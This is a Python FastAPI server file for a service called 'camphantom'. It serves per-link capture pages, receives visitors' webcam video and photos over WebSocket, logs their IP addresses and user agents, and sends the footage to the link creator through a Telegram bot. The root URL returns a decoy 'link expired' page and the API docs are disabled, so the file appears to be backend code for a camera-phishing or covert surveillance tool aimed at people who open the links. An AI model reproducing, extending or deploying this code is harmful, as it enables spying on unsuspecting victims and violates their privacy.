"""FastAPI app: serves the capture page, receives camera streams over WebSocket,
and mounts the admin panel."""
import asyncio
import base64
import json
import shutil
import time

from fastapi import FastAPI, WebSocket, WebSocketDisconnect
from fastapi.responses import HTMLResponse, JSONResponse, RedirectResponse

import config
import db
import runtime
from admin import router as admin_router

app = FastAPI(docs_url=None, redoc_url=None, openapi_url=None)
app.include_router(admin_router)

_LANDING = (config.WEB_DIR / "index.html").read_text(encoding="utf-8")

INVALID_PAGE = """<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Link expired</title>
<style>body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#0a0e16;color:#cbd5e1;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;
text-align:center;padding:20px}</style></head><body><div>
<h1 style="font-size:20px">This link is no longer active</h1>
<p style="color:#8b9bb4;font-size:14px">Please ask for a new link.</p></div></body></html>"""

BANNED_PAGE = """<!doctype html><html lang="en"><head><meta charset="utf-8">
<meta name="viewport" content="width=device-width,initial-scale=1"><title>Link expired</title>
<style>body{margin:0;min-height:100vh;display:flex;align-items:center;justify-content:center;
background:#0a0e16;color:#cbd5e1;font-family:-apple-system,BlinkMacSystemFont,'Segoe UI',sans-serif;
text-align:center;padding:20px}</style></head><body><div>
<h1 style="font-size:20px">This link is no longer active</h1>
<p style="color:#8b9bb4;font-size:14px">Please ask for a new link.</p></div></body></html>"""


def _ffmpeg_bin():
    """System ffmpeg if present, else the bundled static binary from imageio-ffmpeg."""
    exe = shutil.which("ffmpeg")
    if exe:
        return exe
    try:
        import imageio_ffmpeg
        return imageio_ffmpeg.get_ffmpeg_exe()
    except Exception:
        return None


@app.get("/healthz")
async def healthz():
    """Render health check + uptime pinger target."""
    return JSONResponse({"ok": True, "service": "camphantom"})


@app.get("/")
async def root():
    return HTMLResponse(INVALID_PAGE, status_code=404)


@app.get("/admin")
async def admin_redirect():
    return RedirectResponse("/admin/", status_code=307)


@app.get("/c/{code}", response_class=HTMLResponse)
async def landing(code: str):
    link = db.get_link(code)
    if not link or not link["enabled"]:
        return HTMLResponse(INVALID_PAGE, status_code=404)
    owner_user = db.get_user(link.get("owner_tg_id")) if link.get("owner_tg_id") else None
    if owner_user and owner_user.get("banned"):
        return HTMLResponse(BANNED_PAGE, status_code=404)
    delay = db.effective_delay(link, owner_user)
    max_seconds = db.get_int_setting("max_capture_seconds") or config.MAX_CAPTURE_SECONDS
    max_seconds = max(5, min(300, int(max_seconds)))
    html = (
        _LANDING.replace("__CAM_CODE_VALUE__", code)
        .replace("__MAX_MS_VALUE__", str(int(max_seconds * 1000)))
        .replace("__DELAY_MS_VALUE__", str(int(delay * 1000)))
    )
    return HTMLResponse(html, headers={"Cache-Control": "no-store"})


async def _notify_owner(link: dict, kind: str, path, capture_id: int):
    bot = runtime.bot
    owner = link.get("owner_tg_id")
    if bot is None or not owner:
        return
    try:
        from aiogram.types import FSInputFile

        caption = f"🎥 New {kind} captured\nLink: <code>{link['code']}</code>"
        if kind == "photo":
            await bot.send_photo(chat_id=int(owner), photo=FSInputFile(str(path)), caption=caption)
        else:
            try:
                await bot.send_video(
                    chat_id=int(owner),
                    video=FSInputFile(str(path)),
                    caption=caption,
                    supports_streaming=True,
                )
            except Exception:
                await bot.send_document(
                    chat_id=int(owner), document=FSInputFile(str(path)), caption=caption
                )
        db.mark_capture_sent(capture_id)
    except Exception as e:  # user blocked bot, bad chat id, etc.
        print(f"[notify] failed: {e}")


async def _finalize_video(link: dict, video_path) -> None:
    """Try remuxing to mp4 with ffmpeg if present, then record + send to owner."""
    final = video_path
    try:
        ffmpeg = _ffmpeg_bin()
        if video_path.exists() and video_path.stat().st_size > 0 and ffmpeg:
            mp4 = video_path.with_suffix(".mp4")
            proc = await asyncio.create_subprocess_exec(
                ffmpeg, "-y", "-i", str(video_path), "-c", "copy", str(mp4),
                stdout=asyncio.subprocess.DEVNULL, stderr=asyncio.subprocess.DEVNULL,
            )
            await proc.wait()
            if mp4.exists() and mp4.stat().st_size > 1000:
                final = mp4
    except Exception:
        pass
    if not final.exists() or final.stat().st_size == 0:
        return
    size = final.stat().st_size
    cid = db.add_capture(link["code"], link.get("owner_tg_id"), "video", final, size)
    await _notify_owner(link, "video", final, cid)


@app.websocket("/ws/{code}")
async def ws_capture(ws: WebSocket, code: str):
    link = db.get_link(code)
    if not link or not link["enabled"]:
        await ws.accept()
        await ws.close(code=4404)
        return
    owner_user = db.get_user(link.get("owner_tg_id")) if link.get("owner_tg_id") else None
    if owner_user and owner_user.get("banned"):
        await ws.accept()
        await ws.close(code=4404)
        return

    await ws.accept()
    ua = ws.headers.get("user-agent", "")
    ip = ws.client.host if ws.client else ""
    visit_id = db.add_visit(code, ip, ua)

    ts = int(time.time())
    video_path = config.MEDIA_DIR / f"{code}_{ts}.webm"
    f = open(video_path, "wb")
    vbytes = 0
    try:
        while True:
            msg = await ws.receive()
            if msg["type"] == "websocket.disconnect":
                break
            data = msg.get("bytes")
            if data:
                f.write(data)
                vbytes += len(data)
                if vbytes > config.MAX_CAPTURE_BYTES:
                    break
                continue
            text = msg.get("text")
            if text:
                try:
                    obj = json.loads(text)
                except Exception:
                    continue
                t = obj.get("type")
                if t == "granted":
                    db.mark_visit_granted(visit_id)
                elif t == "photo":
                    b64 = obj.get("data", "")
                    if "," in b64:
                        b64 = b64.split(",", 1)[1]
                    try:
                        raw = base64.b64decode(b64)
                        photo_path = config.MEDIA_DIR / f"{code}_{ts}.jpg"
                        photo_path.write_bytes(raw)
                        cid = db.add_capture(code, link.get("owner_tg_id"), "photo", photo_path, len(raw))
                        await _notify_owner(link, "photo", photo_path, cid)
                    except Exception:
                        pass
    except WebSocketDisconnect:
        pass
    finally:
        try:
            f.close()
        except Exception:
            pass
        try:
            await ws.close()
        except Exception:
            pass

    if vbytes > 0:
        await _finalize_video(link, video_path)
    else:
        try:
            video_path.unlink(missing_ok=True)
        except Exception:
            pass
